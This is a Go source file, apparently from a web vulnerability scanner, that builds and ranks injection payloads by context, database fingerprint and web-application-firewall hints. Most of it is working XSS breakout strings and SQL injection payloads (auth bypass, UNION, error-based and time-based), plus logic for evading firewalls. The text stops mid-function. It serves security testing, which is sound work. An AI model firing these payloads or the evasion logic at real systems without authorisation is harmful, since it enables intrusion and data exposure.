package payloadgen

import (
	"crypto/sha256"
	"fmt"
	"sort"
	"strconv"
	"strings"

	"github.com/akha-security/akca/engine/internal/deeptraversal"
	"github.com/akha-security/akca/engine/internal/nosql"
	"github.com/akha-security/akca/engine/internal/reflection"
	"github.com/akha-security/akca/engine/internal/wafintel"
)

func Generate(in Input) GenerationResult {
	in = normalizeInput(in)
	candidates := buildCandidates(in)
	skipped := skippedFamilies(in, candidates)

	compatible := applyProfileCompatibility(candidates, in.Profile)
	skipped = appendUniqueSkips(skipped, compatibilitySkips(candidates, compatible, in.Profile)...)

	filtered := applyLearning(compatible, in.Learn)
	skipped = appendUniqueSkips(skipped, learningSkips(compatible, filtered, in.Learn)...)
	filtered = semanticDedupe(filtered)
	sortPayloads(filtered)
	selected, used := selectPayloads(filtered, in.Budget)
	testCases := buildTestCases(selected)
	estimated := estimateRequests(selected)
	method := in.Profile.NativeMethod
	if method == "" {
		method = in.Profile.Method
	}

	return GenerationResult{
		ScanID: in.Profile.ScanID, Method: method, ParameterLocation: in.Profile.ParameterLocation,
		EndpointURL:       in.Profile.EndpointURL,
		Parameter:         in.Profile.Parameter,
		Tech:              in.Tech,
		Payloads:          selected,
		TestCases:         testCases,
		EstimatedRequests: estimated,
		Shadow:            compareShadow(selected, testCases, used),
		Skipped:           skipped,
		BudgetUsed:        used,
		BudgetLimit:       in.Budget,
	}
}

func normalizeInput(in Input) Input {
	if in.Profile.Context == "" {
		in.Profile.Context = reflection.ContextUnknown
	}
	if strings.TrimSpace(in.Profile.CanaryValue) == "" {
		in.Profile.CanaryValue = stableControlValue(in.Profile, "canary")
	}
	return in
}

func stableControlValue(p reflection.ReflectionProfile, purpose string) string {
	seed := strings.Join([]string{
		p.ScanID, p.EndpointURL, p.Method, p.Parameter, p.ParameterLocation, purpose,
	}, "|")
	sum := sha256.Sum256([]byte(seed))
	return fmt.Sprintf("akca-%s-%x", purpose, sum[:6])
}

func buildCandidates(in Input) []Payload {
	p := in.Profile
	var out []Payload

	add := func(pl Payload) {
		out = append(out, pl)
	}

	add(Payload{
		Value: p.CanaryValue, VulnClass: "control", Variant: "canary", Family: "control",
		ExpectedSignal: "baseline_reflection", Encoding: "none", Priority: 100, NoiseLevel: "low",
		BudgetCost: 1, VerificationStrategy: "baseline_compare", SelectionReason: "canary control",
		RequiredContext: string(p.Context), RiskLevel: "safe", IsControl: true,
	})
	add(Payload{
		Value: stableControlValue(p, "negative"), VulnClass: "control", Variant: "negative", Family: "control",
		ExpectedSignal: "no_reflection", Encoding: "none", Priority: 95, NoiseLevel: "low",
		BudgetCost: 1, VerificationStrategy: "negative_control", SelectionReason: "negative control",
		RequiredContext: string(p.Context), RiskLevel: "safe", IsNegativeControl: true,
	})

	// ReflectionRemoved does not imply safety: stored, DOM, parser and blind
	// sinks may not echo the canary. Keep ContextUnknown so the polyglot suite is
	// used instead of incorrectly assuming an HTML-body reflection.

	for _, pl := range xssPayloads(p) {
		add(pl)
	}
	if shouldIncludeSQLi(in) {
		for _, pl := range sqliPayloads(p, in.Tech) {
			add(pl)
		}
	}
	if shouldIncludeNoSQLi(in) {
		for _, pl := range nosqlPayloads(p) {
			add(pl)
		}
	}
	if shouldIncludeSSTI(in) {
		for _, pl := range sstiPayloads(p, in.Tech) {
			add(pl)
		}
	}
	if shouldIncludeCmdInj(in) {
		for _, pl := range cmdPayloads(p, in.Tech) {
			add(pl)
		}
	}

	// WAF evasion: transform offensive payloads to the detected WAF and try the
	// adapted variants alongside the originals.
	for i := range out {
		out[i] = normalizePayload(out[i], p)
	}
	out = append(out, wafEvasionVariants(in, out)...)
	for i := range out {
		out[i] = rankForTech(out[i], in.Tech)
		out[i] = rankForWAFLearning(out[i], in.WAF)
	}

	return out
}

func normalizePayload(pl Payload, profile reflection.ReflectionProfile) Payload {
	pl.VulnClass = strings.ToLower(strings.TrimSpace(pl.VulnClass))
	pl.Family = strings.ToLower(strings.TrimSpace(pl.Family))
	if pl.Family == "" {
		pl.Family = pl.VulnClass
	}
	pl.Variant = strings.TrimSpace(pl.Variant)
	pl.ExpectedSignal = strings.ToLower(strings.TrimSpace(pl.ExpectedSignal))
	if pl.Encoding == "" {
		pl.Encoding = "none"
	}
	if pl.TransportEncoding == "" {
		pl.TransportEncoding = transportEncodingForProfile(profile)
	}
	if pl.BudgetCost <= 0 {
		pl.BudgetCost = 1
	}
	if pl.EstimatedRequests <= 0 {
		pl.EstimatedRequests = estimatedRequestsForPayload(pl)
	}
	if pl.NoiseLevel == "" {
		pl.NoiseLevel = "medium"
	}
	if pl.RequiredContext == "" {
		pl.RequiredContext = string(profile.Context)
	}
	if pl.RiskLevel == "" {
		pl.RiskLevel = "active"
	}
	if pl.IsControl || pl.IsNegativeControl {
		pl.RiskLevel = "safe"
	}
	if pl.VerificationStrategy == "" {
		pl.VerificationStrategy = "signal_compare"
	}
	if pl.Technique == "" {
		pl.Technique = inferTechnique(pl)
	}
	if pl.ProbeRole == "" {
		pl.ProbeRole = inferProbeRole(pl)
	}
	if pl.SelectionReason == "" {
		pl.SelectionReason = pl.VulnClass + " candidate"
	}
	pl.Priority = clampPriority(pl.Priority)
	pl = rankForProfile(pl, profile)
	pl.SemanticKey = semanticKey(pl)
	return pl
}

func clampPriority(priority int) int {
	if priority < 0 {
		return 0
	}
	if priority > 100 {
		return 100
	}
	return priority
}

func rankForProfile(pl Payload, profile reflection.ReflectionProfile) Payload {
	if pl.IsControl || pl.IsNegativeControl {
		return pl
	}
	location := strings.ToLower(strings.TrimSpace(profile.ParameterLocation))
	contentType := strings.ToLower(profile.ContentType)

	if profile.Stable && (pl.Family == "xss" || pl.Family == "ssti") {
		pl.Priority += 4
	}
	if !profile.Stable && (pl.Family == "xss" || pl.Family == "ssti") {
		pl.Priority -= 8
		pl.SelectionReason += "; deprioritized on unstable reflection"
	}
	if profile.HoneypotSuspected {
		pl.Priority -= 20
		pl.SelectionReason += "; cautious ranking for suspected honeypot"
	}
	if strings.Contains(contentType, "json") || location == "json" || location == "graphql" {
		switch pl.Family {
		case "nosql":
			pl.Priority += 12
		case "sqli", "ssti":
			pl.Priority += 3
		}
	}
	if location == "header" || location == "cookie" {
		if pl.Family == "xss" {
			pl.Priority -= 10
		}
		if pl.Family == "command_injection" || pl.Family == "sqli" {
			pl.Priority += 2
		}
	}
	if pl.Family == "xss" && profile.Context == reflection.ContextAttribute {
		quote := strings.ToLower(strings.TrimSpace(profile.QuoteType))
		switch {
		case strings.Contains(quote, "single") && strings.Contains(pl.Variant, "single"):
			pl.Priority += 6
		case strings.Contains(quote, "double") && !strings.Contains(pl.Variant, "single"):
			pl.Priority += 6
		case quote != "" && quote != "none":
			pl.Priority -= 3
		}
	}
	if pl.WAFAdapted {
		pl.Priority += 5
	}
	pl.Priority = clampPriority(pl.Priority)
	return pl
}

func rankForTech(pl Payload, tech TechHints) Payload {
	if pl.Family != "sqli" || pl.IsControl || pl.IsNegativeControl {
		return pl
	}
	detected := normalizeDatabaseFamily(tech.Database)
	payloadDB := payloadDatabaseFamily(pl)
	if detected == "" || payloadDB == "" {
		return pl
	}
	if detected == payloadDB {
		pl.Priority += 12
		pl.SelectionReason += "; boosted by matching " + detected + " fingerprint"
	} else {
		pl.Priority -= 18
		pl.SelectionReason += "; fallback for non-matching database fingerprint"
	}
	pl.Priority = clampPriority(pl.Priority)
	return pl
}

func blockedCharSymbol(token string) string {
	switch token {
	case "single_quote":
		return "'"
	case "double_quote":
		return `"`
	case "angle_bracket":
		return "<"
	case "semicolon":
		return ";"
	case "pipe":
		return "|"
	default:
		return ""
	}
}

func rankForWAFLearning(pl Payload, waf WAFHints) Payload {
	// If an unencoded payload contains characters known to be blocked by the WAF
	// in raw form, deprioritize it before adapted variants are considered.
	if !pl.WAFAdapted {
		if len(waf.BlockedChars) > 0 && (pl.Encoding == "none" || pl.Encoding == "") {
			for _, bc := range waf.BlockedChars {
				rawChar := blockedCharSymbol(bc)
				if rawChar != "" && strings.Contains(pl.Value, rawChar) {
					pl.Priority -= 15
					pl.SelectionReason += "; deprioritized due to WAF blocked character (" + bc + ")"
				}
			}
		}
		pl.Priority = clampPriority(pl.Priority)
		return pl
	}
	if observed := tomographyURLTechnique(waf, pl.TransportEncoding); observed != "" &&
		encodingTechniqueMatches(strings.ToLower(strings.TrimSpace(pl.Encoding)), observed) {
		pl.Priority += 16
		pl.SelectionReason += "; matched observed query decode depth"
	}
	if len(waf.BlockedChars) > 0 {
		for _, bc := range waf.BlockedChars {
			rawChar := blockedCharSymbol(bc)
			if rawChar != "" && strings.Contains(pl.Value, rawChar) {
				if pl.Encoding == "none" || pl.Encoding == "" {
					pl.Priority -= 15
					pl.SelectionReason += "; deprioritized due to WAF blocked character (" + bc + ")"
				}
			} else if rawChar != "" && !strings.Contains(pl.Value, rawChar) && (pl.Encoding == "double_url" || pl.Encoding == "unicode" || pl.Encoding == "unicode_url" || pl.Encoding == "json_unicode") {
				// Successfully encoded past blocked character
				pl.Priority += 5
			}
		}
	}

	if len(waf.PreferredTechniques) == 0 {
		pl.Priority = clampPriority(pl.Priority)
		return pl
	}
	encoding := strings.ToLower(strings.TrimSpace(pl.Encoding))
	for i, technique := range waf.PreferredTechniques {
		technique = strings.ToLower(strings.TrimSpace(technique))
		if technique == "" || strings.HasPrefix(technique, "protocol:") {
			continue
		}
		if encodingTechniqueMatches(encoding, technique) {
			boost := 12 - i*2
			if boost < 2 {
				boost = 2
			}
			pl.Priority += boost
			pl.SelectionReason += "; boosted by WAF learning for " + technique
			break
		}
	}
	pl.Priority = clampPriority(pl.Priority)
	return pl
}

func encodingTechniqueMatches(encoding, technique string) bool {
	if encoding == technique {
		return true
	}
	for _, part := range strings.Split(encoding, "_") {
		if part == technique {
			return true
		}
	}
	return strings.Contains(encoding, technique)
}

func normalizeDatabaseFamily(database string) string {
	db := strings.ToLower(database)
	switch {
	case strings.Contains(db, "mysql") || strings.Contains(db, "maria"):
		return "mysql"
	case strings.Contains(db, "postgres"):
		return "postgres"
	case strings.Contains(db, "mssql") || strings.Contains(db, "sql server"):
		return "mssql"
	case strings.Contains(db, "oracle"):
		return "oracle"
	case strings.Contains(db, "sqlite"):
		return "sqlite"
	default:
		return ""
	}
}

func payloadDatabaseFamily(pl Payload) string {
	haystack := strings.ToLower(pl.Variant + " " + pl.ExpectedSignal + " " + pl.Value)
	switch {
	case strings.Contains(haystack, "pg_sleep") || strings.Contains(haystack, "pg_cast") || strings.Contains(haystack, "postgres"):
		return "postgres"
	case strings.Contains(haystack, "waitfor") || strings.Contains(haystack, "mssql") || strings.Contains(haystack, "convert"):
		return "mssql"
	case strings.Contains(haystack, "dbms_") || strings.Contains(haystack, "oracle") || strings.Contains(haystack, "ctxsys") || strings.Contains(haystack, "utl_inaddr"):
		return "oracle"
	case strings.Contains(haystack, "randomblob") || strings.Contains(haystack, "sqlite"):
		return "sqlite"
	case strings.Contains(haystack, "sleep") || strings.Contains(haystack, "benchmark") ||
		strings.Contains(haystack, "extractvalue") || strings.Contains(haystack, "updatexml") ||
		strings.Contains(haystack, "gtid_subset") || strings.Contains(haystack, "json_keys") ||
		strings.Contains(haystack, "group_concat") || strings.Contains(haystack, "mysql"):
		return "mysql"
	default:
		return ""
	}
}

// ---------------------------------------------------------------------------
// XSS (context aware)
// ---------------------------------------------------------------------------

func xssPayloads(p reflection.ReflectionProfile) []Payload {
	var out []Payload
	quote := strings.ToLower(strings.TrimSpace(p.QuoteType))
	switch p.Context {
	case reflection.ContextHTML:
		out = append(out, xssHTMLPayloads(p)...)
	case reflection.ContextAttribute:
		switch {
		case strings.Contains(quote, "single"):
			out = append(out,
				xssPayload(p, "attr_breakout_single", `' onmouseover=alert(1) x='`, "event_handler_single", 92, 2),
				xssPayload(p, "attr_focus_single", `' onfocus=alert(1) autofocus='`, "event_handler_single", 90, 2),
				xssPayload(p, "attr_pointer_single", `' onpointerenter=alert(1) x='`, "event_handler_single", 89, 2),
				xssPayload(p, "attr_close_single", `'><svg/onload=alert(1)>`, "tag_breakout", 88, 2),
				xssPayload(p, "attr_close_img_single", `'><img src=x onerror=alert(1)>`, "dom_mutation", 87, 2),
				xssPayload(p, "attr_close_script_single", `'><script>alert(1)</script>`, "script_breakout", 86, 2),
				xssPayload(p, "attr_anim_single", `' style="animation-name:x" onanimationstart=alert(1) '`, "event_handler_single", 84, 2),
			)
		case strings.Contains(quote, "none"):
			out = append(out,
				xssPayload(p, "attr_unquoted_focus", ` onfocus=alert(1) autofocus `, "event_handler", 92, 2),
				xssPayload(p, "attr_unquoted_over", ` onmouseover=alert(1) `, "event_handler", 90, 2),
				xssPayload(p, "attr_unquoted_pointer", ` onpointerenter=alert(1) `, "event_handler", 89, 2),
				xssPayload(p, "attr_unquoted_close", `><svg/onload=alert(1)>`, "tag_breakout", 88, 2),
				xssPayload(p, "attr_unquoted_img", `><img src=x onerror=alert(1)>`, "dom_mutation", 87, 2),
				xssPayload(p, "attr_unquoted_script", `><script>alert(1)</script>`, "script_breakout", 85, 2),
			)
		default: // double quote or generic
			out = append(out,
				xssPayload(p, "attr_breakout", `" onfocus=alert(1) autofocus="`, "event_handler", 92, 2),
				xssPayload(p, "attr_pointer_double", `" onpointerenter=alert(1) x="`, "event_handler", 90, 2),
				xssPayload(p, "attr_breakout_single", `' onmouseover=alert(1) x='`, "event_handler_single", 85, 2),
				xssPayload(p, "attr_close_tag", `"><img src=x onerror=alert(1)>`, "tag_breakout", 88, 2),
				xssPayload(p, "attr_svg_tag", `"><svg/onload=alert(1)>`, "tag_breakout", 86, 2),
				xssPayload(p, "attr_script_tag", `"><script>alert(1)</script>`, "script_breakout", 85, 2),
				xssPayload(p, "attr_anim_double", `" style="animation-name:x" onanimationstart=alert(1) "`, "event_handler", 83, 2),
			)
		}
	case reflection.ContextJavaScript:
		switch {
		case strings.Contains(quote, "backtick"):
			out = append(out,
				xssPayload(p, "js_template", "${alert(1)}", "js_template_eval", 95, 2),
				xssPayload(p, "js_template_breakout", "`+alert(1)+`", "js_template_eval", 90, 2),
				xssPayload(p, "js_template_semicolon", "`;alert(1);//", "js_execution", 89, 2),
				xssPayload(p, "js_close_script", `</script><svg/onload=alert(1)>`, "script_breakout", 88, 2),
				xssPayload(p, "js_close_script_tag", `</script><script>alert(1)</script>`, "script_breakout", 86, 2),
			)
		case strings.Contains(quote, "single"):
			out = append(out,
				xssPayload(p, "js_breakout_single", `';alert(1)//`, "js_execution", 94, 2),
				xssPayload(p, "js_expr_single", `'-alert(1)-'`, "js_execution", 89, 2),
				xssPayload(p, "js_backslash_single", `\';alert(1)//`, "js_execution", 87, 2),
				xssPayload(p, "js_unicode_single", `\u0027;alert(1)//`, "js_execution", 85, 2),
				xssPayload(p, "js_close_script", `</script><svg/onload=alert(1)>`, "script_breakout", 88, 2),
				xssPayload(p, "js_close_script_tag", `</script><script>alert(1)</script>`, "script_breakout", 86, 2),
			)
		case strings.Contains(quote, "double"):
			out = append(out,
				xssPayload(p, "js_breakout_double", `";alert(1)//`, "js_execution_double", 94, 2),
				xssPayload(p, "js_expr_double", `"-alert(1)-"`, "js_execution_double", 89, 2),
				xssPayload(p, "js_backslash_double", `\";alert(1)//`, "js_execution_double", 87, 2),
				xssPayload(p, "js_unicode_double", `\u0022;alert(1)//`, "js_execution_double", 85, 2),
				xssPayload(p, "js_close_script", `</script><svg/onload=alert(1)>`, "script_breakout", 88, 2),
				xssPayload(p, "js_close_script_tag", `</script><script>alert(1)</script>`, "script_breakout", 86, 2),
			)
		default:
			out = append(out,
				xssPayload(p, "js_breakout", `';alert(1)//`, "js_execution", 92, 2),
				xssPayload(p, "js_breakout_double", `";alert(1)//`, "js_execution_double", 90, 2),
				xssPayload(p, "js_expr_single", `'-alert(1)-'`, "js_execution", 87, 2),
				xssPayload(p, "js_expr_double", `"-alert(1)-"`, "js_execution_double", 86, 2),
				xssPayload(p, "js_template", "${alert(1)}", "js_template_eval", 85, 2),
				xssPayload(p, "js_close_script", `</script><svg/onload=alert(1)>`, "script_breakout", 88, 2),
				xssPayload(p, "js_close_script_tag", `</script><script>alert(1)</script>`, "script_breakout", 84, 2),
			)
		}
	case reflection.ContextURL:
		out = append(out,
			xssPayload(p, "url_scheme", `javascript:alert(1)`, "url_scheme_execution", 85, 2),
			xssPayload(p, "url_scheme_comment", `javascript://%0aalert(1)`, "url_scheme_execution", 83, 2),
			xssPayload(p, "url_scheme_entity", `&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;:alert(1)`, "url_scheme_execution", 81, 2),
			xssPayload(p, "url_attr_breakout", `"><svg/onload=alert(1)>`, "dom_mutation_svg", 80, 2),
			xssPayload(p, "url_attr_focus", `" onfocus=alert(1) autofocus="`, "event_handler", 79, 2),
			xssPayload(p, "url_data", `data:text/html,<script>alert(1)</script>`, "url_data_scheme", 78, 2),
		)
	case reflection.ContextJSON:
		out = append(out,
			xssPayload(p, "json_break", `","x":"<img src=x onerror=alert(1)>"}`, "json_structure_break", 76, 2),
			xssPayload(p, "json_svg", `</script><svg/onload=alert(1)>`, "script_breakout", 75, 2),
			xssPayload(p, "json_script", `</script><script>alert(1)</script>`, "json_script_break", 72, 2),
			xssPayload(p, "json_unicode_img", `\u003cimg src=x onerror=alert(1)\u003e`, "dom_mutation", 74, 2),
			xssPayload(p, "json_unicode_script", `\u003cscript\u003ealert(1)\u003c/script\u003e`, "script_breakout", 71, 2),
			xssPayload(p, "json_js_break", `\"-alert(1)-\"`, "js_execution_double", 70, 2),
		)
	case reflection.ContextCSS:
		out = append(out,
			xssPayload(p, "css_breakout_svg", `</style><svg/onload=alert(1)>`, "style_breakout", 76, 2),
			xssPayload(p, "css_breakout_script", `</style><script>alert(1)</script>`, "style_breakout", 74, 2),
			xssPayload(p, "css_breakout_img", `</style><img src=x onerror=alert(1)>`, "style_breakout", 73, 2),
			xssPayload(p, "css_attr_break", `" onfocus=alert(1) autofocus="`, "event_handler", 72, 2),
			xssPayload(p, "css_attr_single", `' onmouseover=alert(1) x='`, "event_handler_single", 71, 2),
			xssPayload(p, "css_expression", `expression(alert(1))`, "style_breakout", 70, 2),
		)
	case reflection.ContextXML:
		out = append(out,
			xssPayload(p, "xml_cdata_breakout", `]]><svg/onload=alert(1)>`, "xml_cdata_breakout", 76, 2),
			xssPayload(p, "xml_cdata_script", `]]><script>alert(1)</script>`, "xml_cdata_breakout", 74, 2),
			xssPayload(p, "xml_tag_breakout", `</x><svg/onload=alert(1)>`, "xml_tag_breakout", 72, 2),
			xssPayload(p, "xml_xhtml_ns", `<x xmlns="http://www.w3.org/1999/xhtml"><script>alert(1)</script></x>`, "script_breakout", 71, 2),
		)
	case reflection.ContextComment:
		out = append(out,
			xssPayload(p, "comment_breakout", `--><svg/onload=alert(1)>`, "comment_breakout", 76, 2),
			xssPayload(p, "comment_break_html5", `--!><svg/onload=alert(1)>`, "comment_breakout", 75, 2),
			xssPayload(p, "comment_img_breakout", `--><img src=x onerror=alert(1)>`, "dom_mutation", 74, 2),
			xssPayload(p, "comment_script_breakout", `--><script>alert(1)</script>`, "comment_script_breakout", 73, 2),
		)
	default:
		// Unknown/XML/comment context — send full polyglot suite (thorough scan).
		out = append(out, xssPolyglotPayloads(p)...)
	}
	return out
}

func xssHTMLPayloads(p reflection.ReflectionProfile) []Payload {
	return []Payload{
		xssPayload(p, "html_img_onerror", `<img src=x onerror=alert(1)>`, "dom_mutation", 92, 2),
		xssPayload(p, "html_svg_onload", `"><svg/onload=alert(1)>`, "dom_mutation_svg", 90, 2),
		xssPayload(p, "html_script_break", `</script><svg/onload=alert(1)>`, "script_breakout", 88, 2),
		xssPayload(p, "html_body_pageshow", `<body onpageshow=alert(1)>`, "dom_mutation", 86, 2),
		xssPayload(p, "html_details", `<details/open/ontoggle=alert(1)>`, "dom_mutation_details", 84, 2),
		xssPayload(p, "html_svg_animate", `<svg><animate onbegin=alert(1) attributeName=x>`, "dom_mutation_svg", 83, 2),
		xssPayload(p, "html_audio_onerror", `<audio src=x onerror=alert(1)>`, "dom_mutation_audio", 82, 2),
		xssPayload(p, "html_video_source", `<video><source src=x onerror=alert(1)></video>`, "dom_mutation_video", 81, 2),
		xssPayload(p, "html_iframe_srcdoc", `<iframe srcdoc="&lt;script&gt;alert(1)&lt;/script&gt;">`, "iframe_srcdoc", 80, 2),
		xssPayload(p, "html_input_focus", `<input onfocus=alert(1) autofocus>`, "event_handler", 79, 2),
		xssPayload(p, "html_math_xlink", `<math><a xlink:href=javascript:alert(1)>x`, "dom_mutation_math", 78, 2),
	}
}

// xssPolyglotPayloads covers every common injection context when reflection context is unknown.
func xssPolyglotPayloads(p reflection.ReflectionProfile) []Payload {
	out := xssHTMLPayloads(p)
	out = append(out,
		xssPayload(p, "poly_attr", `" onfocus=alert(1) autofocus="`, "event_handler", 88, 2),
		xssPayload(p, "poly_js", `';alert(1)//`, "js_execution", 87, 2),
		xssPayload(p, "poly_script_break", `</script><svg/onload=alert(1)>`, "script_breakout", 86, 2),
		xssPayload(p, "poly_svg", `<svg/onload=alert(1)>`, "dom_mutation_svg", 85, 2),
		xssPayload(p, "poly_body", `<body onload=alert(1)>`, "dom_mutation", 84, 2),
		xssPayload(p, "poly_marquee", `<marquee onstart=alert(1)>`, "dom_mutation", 82, 2),
		xssPayload(p, "poly_url", `javascript:alert(1)`, "url_scheme_execution", 80, 2),
		xssPayload(p, "poly_json", `"><img src=x onerror=alert(1)>`, "json_structure_break", 78, 2),
	)
	return out
}

// ---------------------------------------------------------------------------
// SQLi (database aware)
// ---------------------------------------------------------------------------

func sqliPayloads(p reflection.ReflectionProfile, tech TechHints) []Payload {
	var out []Payload
	out = append(out,
		sqliPayload(p, "error_single_quote", `'`, "sql_error", 72, 1),
		sqliPayload(p, "error_double_quote", `"`, "sql_error_dquote", 60, 1),
		sqliPayload(p, "error_backslash", `\`, "sql_error_backslash", 58, 1),
		sqliPayload(p, "error_paren_quote", `')`, "sql_error", 64, 1),
		sqliPayload(p, "error_double_paren", `")`, "sql_error_dquote", 62, 1),
		sqliPayload(p, "order_by_probe", `' ORDER BY 10-- -`, "sql_error", 65, 1),
		sqliPayload(p, "group_concat", `' AND 1=GROUP_CONCAT(1,2)-- -`, "sql_error", 63, 2),
		// Cross-database error functions
		sqliPayload(p, "extractvalue", `' AND extractvalue(1,concat(0x7e,version()))-- -`, "sql_error_extractvalue", 60, 2),
		sqliPayload(p, "updatexml", `' AND updatexml(1,concat(0x7e,version()),1)-- -`, "sql_error_updatexml", 58, 2),
		sqliPayload(p, "error_gtid_subset", `' AND GTID_SUBSET(CONCAT(0x7e,(SELECT version()),0x7e),1)-- -`, "sql_error_gtid", 68, 2),
		sqliPayload(p, "error_json_keys", `' AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,version(),0x7e)) USING utf8)))-- -`, "sql_error_json", 67, 2),
		sqliPayload(p, "error_mssql_convert", `' AND 1=CONVERT(INT, (SELECT @@version))-- -`, "sql_error_mssql", 68, 2),
		sqliPayload(p, "error_oracle_ctxsys", `' AND 1=CTXSYS.DRITHSX.SN(1, (SELECT banner FROM v$version WHERE rownum=1))-- -`, "sql_error_oracle", 66, 2),
		sqliPayload(p, "pg_cast_error", `' AND (SELECT 1 FROM CAST((SELECT version()) AS INT))--`, "sql_error", 71, 2),
		// Boolean & Auth bypass
		sqliPayload(p, "boolean_quoted_or", `' OR '1'='1`, "boolean_differential", 80, 2),
		sqliPayload(p, "boolean_numeric_or", ` OR 1=1`, "boolean_differential", 79, 2),
		sqliPayload(p, "boolean_paren_or", `') OR ('1'='1`, "boolean_differential", 81, 2),
		sqliPayload(p, "boolean_limit_or", `' OR 1=1 LIMIT 1-- -`, "boolean_differential", 78, 2),
		// Union-based
		sqliPayload(p, "union_select_null", `' UNION SELECT NULL,NULL,NULL-- -`, "union_select", 75, 2),
		sqliPayload(p, "union_all_nulls", `' UNION ALL SELECT NULL,NULL,NULL,NULL-- -`, "union_select", 74, 2),
		// Timing & Polyglots
		sqliPayload(p, "mysql_xor_if_sleep", `0'XOR(if(now()=sysdate(),sleep(6),0))XOR'Z`, "timing_mysql_xor", 82, 3),
		sqliPayload(p, "stacked_sleep", `'; SELECT SLEEP(5)-- -`, "timing_stacked", 62, 3),
		sqliPayload(p, "nested_sleep_quote", `",(select * from (select(sleep(10)))a)`, "timing_mysql_nested", 78, 2),
		sqliPayload(p, "nested_sleep_comma", `',(select * from (select(sleep(10)))a)-- -`, "timing_mysql_nested", 77, 2),
		sqliPayload(p, "waitfor_delay", `';WAITFOR DELAY '0:0:5'--`, "timing_mssql", 75, 3),
		sqliPayload(p, "waitfor_delay_spaced", `' WAITFOR DELAY '0:0:5'--`, "timing_mssql", 74, 3),
		sqliPayload(p, "pg_sleep_stacked", `'; SELECT pg_sleep(10)-- -`, "timing_postgres", 77, 3),
		sqliPayload(p, "pg_sleep_concat", `'||(SELECT pg_sleep(10))-- -`, "timing_postgres_concat", 76, 3),
		sqliPayload(p, "pg_sleep_and", `' AND (SELECT pg_sleep(10))-- -`, "timing_postgres", 75, 3),
		sqliPayload(p, "pg_sleep_nested", `",(SELECT pg_sleep(10) FROM (SELECT 1)a)-- -`, "timing_postgres", 74, 3),
		sqliPayload(p, "pg_sleep_subquery", `' AND (SELECT pg_sleep(10) FROM (SELECT 1)a)-- -`, "timing_postgres", 73, 3),
		sqliPayload(p, "sqli_polyglot_sleep", `SLEEP(5) /*' or SLEEP(5) or '" or SLEEP(5) or "*/`, "timing_stacked", 69, 3),
	)

	db := strings.ToLower(tech.Database)
	lang := strings.ToLower(tech.BackendLanguage)

	switch {
	case strings.Contains(db, "mysql") || strings.Contains(db, "maria"):
		out = append(out,
			sqliPayload(p, "mysql_gtid_error", `' AND GTID_SUBSET(CONCAT(0x7e,(SELECT version()),0x7e),1)-- -`, "sql_error_gtid", 75, 2),
			sqliPayload(p, "mysql_json_keys_error", `' AND JSON_KEYS((SELECT CONVERT((SELECT CONCAT(0x7e,version(),0x7e)) USING utf8)))-- -`, "sql_error_json", 74, 2),
			sqliTime(p, "mysql_sleep", `' AND SLEEP(5)-- -`, "timing_mysql"),
			sqliTime(p, "mysql_sleep_numeric", ` AND SLEEP(5)`, "timing_mysql"),
			sqliTime(p, "mysql_xor_if_sleep_db", `0'XOR(if(now()=sysdate(),sleep(6),0))XOR'Z`, "timing_mysql_xor"),
			sqliTime(p, "mysql_sleep_paren", `' AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -`, "timing_mysql_nested"),
			sqliTime(p, "mysql_sleep_double", `" AND (SELECT * FROM (SELECT(SLEEP(5)))a)-- -`, "timing_mysql_nested"),
			sqliTime(p, "mysql_or_sleep", `' OR SLEEP(5)-- -`, "timing_mysql"),
			sqliTime(p, "mysql_benchmark", `' AND BENCHMARK(3000000,MD5(1))-- -`, "timing_mysql_benchmark"),
			sqliTime(p, "mysql_if_sleep", `' AND IF(1=1,SLEEP(5),0)-- -`, "timing_mysql_if"),
			sqliTime(p, "mysql_order_by_sleep", `(SELECT(SLEEP(5)))`, "timing_mysql_nested"),
		)
	case strings.Contains(db, "postgres"):
		out = append(out,
			sqliPayload(p, "pg_cast_num_error", `' AND (SELECT 1 FROM CAST((SELECT current_user) AS NUMERIC))-- -`, "sql_error", 70, 2),
			sqliTime(p, "pg_sleep", `'; SELECT pg_sleep(10)-- -`, "timing_postgres"),
			sqliTime(p, "pg_sleep_numeric", ` AND (SELECT 1 FROM (SELECT pg_sleep(10))a)=1`, "timing_postgres"),
			sqliTime(p, "pg_sleep_concat", `'||(SELECT pg_sleep(10))-- -`, "timing_postgres_concat"),
			sqliTime(p, "pg_sleep_and", `' AND (SELECT pg_sleep(10))-- -`, "timing_postgres"),
			sqliTime(p, "pg_sleep_from", `' AND (SELECT pg_sleep(10) FROM (SELECT 1)a)-- -`, "timing_postgres"),
			sqliTime(p, "pg_sleep_null", `' AND (SELECT 1 FROM (SELECT pg_sleep(10))a)-- -`, "timing_postgres"),
		)
	case strings.Contains(db, "mssql") || strings.Contains(db, "sql server"):
		out = append(out,
			sqliPayload(p, "mssql_user_convert", `' AND 1=CONVERT(INT, (SELECT user_name()))-- -`, "sql_error_mssql", 70, 2),
			sqliTime(p, "mssql_waitfor", `'; WAITFOR DELAY '0:0:5'-- -`, "timing_mssql"),
			sqliTime(p, "mssql_waitfor_numeric", ` WAITFOR DELAY '0:0:5'`, "timing_mssql"),
			sqliTime(p, "mssql_waitfor_if", `' IF 1=1 WAITFOR DELAY '0:0:5'-- -`, "timing_mssql_if"),
		)
	case strings.Contains(db, "oracle"):
		out = append(out,
			sqliPayload(p, "oracle_utl_inaddr", `' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT banner FROM v$version WHERE rownum=1))-- -`, "sql_error_oracle", 70, 2),
			sqliTime(p, "oracle_sleep", `' AND DBMS_LOCK.SLEEP(5)-- -`, "timing_oracle"),
			sqliTime(p, "oracle_dbms_pipe", `' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)-- -`, "timing_oracle_pipe"),
			sqliTime(p, "oracle_pipe_numeric", ` AND 1=DBMS_PIPE.RECEIVE_MESSAGE('a',5)`, "timing_oracle_pipe"),
		)
	case strings.Contains(db, "sqlite"):
		out = append(out,
			sqliPayload(p, "sqlite_cast_error", `' AND 1=CAST((SELECT sqlite_version()) AS INT)-- -`, "sql_error", 70, 2),
			sqliTime(p, "sqlite_randomblob", `' AND 1=randomblob(100000000)-- -`, "timing_sqlite"),
			sqliTime(p, "sqlite_randomblob_numeric", ` AND 1=randomblob(100000000)`, "timing_sqlite"),
			sqliTime(p, "sqlite_hex_randomblob", `' AND 1=like('ABCDEFG',upper(hex(randomblob(50000000))))-- -`, "timing_sqlite"),
		)
	default:
